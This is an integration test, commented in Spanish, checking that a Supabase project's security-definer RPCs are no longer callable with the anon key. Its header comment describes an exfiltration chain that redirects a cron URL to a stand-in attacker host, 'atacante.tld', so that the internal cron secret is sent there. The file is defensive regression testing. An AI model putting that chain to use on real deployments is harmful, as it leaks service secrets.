/**
 * T-163 · Las 6 RPC `security definer` ya no son invocables sin sesión.
 *
 * Hallazgo A2 de la auditoría, escalado a crítico: en Supabase
 * `revoke ... from public` NO quita el grant nominal que ALTER DEFAULT PRIVILEGES
 * le da a `anon`, así que 6 funciones quedaron invocables con la anon key pública
 * vía POST /rest/v1/rpc/. La cadena peor:
 *
 *   set_cron_vault_secret('cron_dispatch_base_url', 'https://atacante.tld')
 *   → process_pending_reminders() hace net.http_post a esa URL
 *     con 'X-Internal-Cron-Secret' en el header
 *   ⇒ el INTERNAL_CRON_SECRET sale hacia un host arbitrario.
 *
 * DISEÑO DEL TEST — importa, porque un test mal armado acá EJECUTA lo que quiere
 * prohibir:
 *  - Se asserta el código `42501` (insufficient_privilege) EXACTO, no "hubo error".
 *    Si el revoke fallara, estas funciones correrían de verdad; el código exacto es
 *    lo que distingue "bloqueada" de "corrió y falló por otra razón".
 *  - A `set_cron_vault_secret` se le pasa un `secret_name` FUERA del allowlist. Si
 *    el revoke fallara, la función corta en su propio guard sin tocar Vault. Nunca
 *    se escribe un secret real, ni siquiera en el caso malo.
 *  - El positivo de service_role usa ese mismo nombre inválido: llegar al error del
 *    allowlist (P0001) prueba que pasó el chequeo de privilegios SIN ejecutar nada.
 *    Así se verifica que no sobre-revoqué, sin correr el reaper ni mandar mails.
 *
 * Los cron jobs no entran en riesgo: corren como `postgres` (verificado en
 * cron.job.username), que es owner y conserva EXECUTE siempre.
 *
 * Correr local: `set -a && source .env.local && set +a && pnpm test:integration src/tests/integration/t163-secdef-rpc-grants.test.ts`.
 */
import type { Database } from '@/shared/supabase/types';
import { createClient as createSbClient } from '@supabase/supabase-js';
import { describe, expect, it } from 'vitest';

const url = process.env.NEXT_PUBLIC_SUPABASE_URL;
const anonKey = process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY;
const serviceKey = process.env.SUPABASE_SERVICE_ROLE_KEY;

if (!url || !anonKey || !serviceKey) {
  throw new Error(
    'Tests requieren NEXT_PUBLIC_SUPABASE_URL, NEXT_PUBLIC_SUPABASE_ANON_KEY y SUPABASE_SERVICE_ROLE_KEY.\n' +
      'Correr con: `set -a && source .env.local && set +a && pnpm test:integration`',
  );
}

/** Postgres insufficient_privilege. */
const INSUFFICIENT_PRIVILEGE = '42501';
/** raise exception de plpgsql (el guard de allowlist de set_cron_vault_secret). */
const RAISE_EXCEPTION = 'P0001';

/** Nombre deliberadamente FUERA del allowlist ['cron_dispatch_secret', 'cron_dispatch_base_url']. */
const NOMBRE_INVALIDO = 't163-nombre-invalido-a-proposito';

const anon = createSbClient<Database>(url, anonKey, { auth: { persistSession: false } });
const admin = createSbClient<Database>(url, serviceKey, {
  auth: { persistSession: false, autoRefreshToken: false },
});

/** Las 5 sin argumentos. `as never` porque el tipo generado no las expone a este rol. */
const RPCS_SIN_ARGS = [
  'process_pending_reminders',
  'process_pending_billing_dunning',
  'process_dunning_recovery',
  'process_epp_weekly_summary',
  'process_subscription_churn',
] as const;

describe('T-163 · anon no puede invocar las RPC security definer', () => {
  it.each(RPCS_SIN_ARGS)('anon → %s() da 42501', async (fn) => {
    const { error } = await anon.rpc(fn as never);

    expect(error).not.toBeNull();
    expect(error?.code).toBe(INSUFFICIENT_PRIVILEGE);
  });

  it('anon → set_cron_vault_secret() da 42501 (el eslabón de la exfiltración)', async () => {
    const { error } = await anon.rpc(
      'set_cron_vault_secret' as never,
      {
        secret_name: NOMBRE_INVALIDO,
        new_value: 'irrelevante',
      } as never,
    );

    expect(error).not.toBeNull();
    // 42501 = cortó en privilegios. Si diera P0001 significaría que ENTRÓ a la
    // función y solo la frenó el allowlist → el revoke no funcionó.
    expect(error?.code).toBe(INSUFFICIENT_PRIVILEGE);
  });
});

describe('T-163 · service_role conserva EXECUTE (no se sobre-revocó)', () => {
  it('service_role entra a set_cron_vault_secret y la frena el allowlist, no los privilegios', async () => {
    const { error } = await admin.rpc(
      'set_cron_vault_secret' as never,
      {
        secret_name: NOMBRE_INVALIDO,
        new_value: 'irrelevante',
      } as never,
    );

    // Llegar al guard de allowlist prueba que pasó el chequeo de privilegios.
    // No se escribió nada en Vault: el guard corta antes del update_secret.
    expect(error).not.toBeNull();
    expect(error?.code).toBe(RAISE_EXCEPTION);
    expect(error?.message).toMatch(/solo se permiten/i);
  });
});
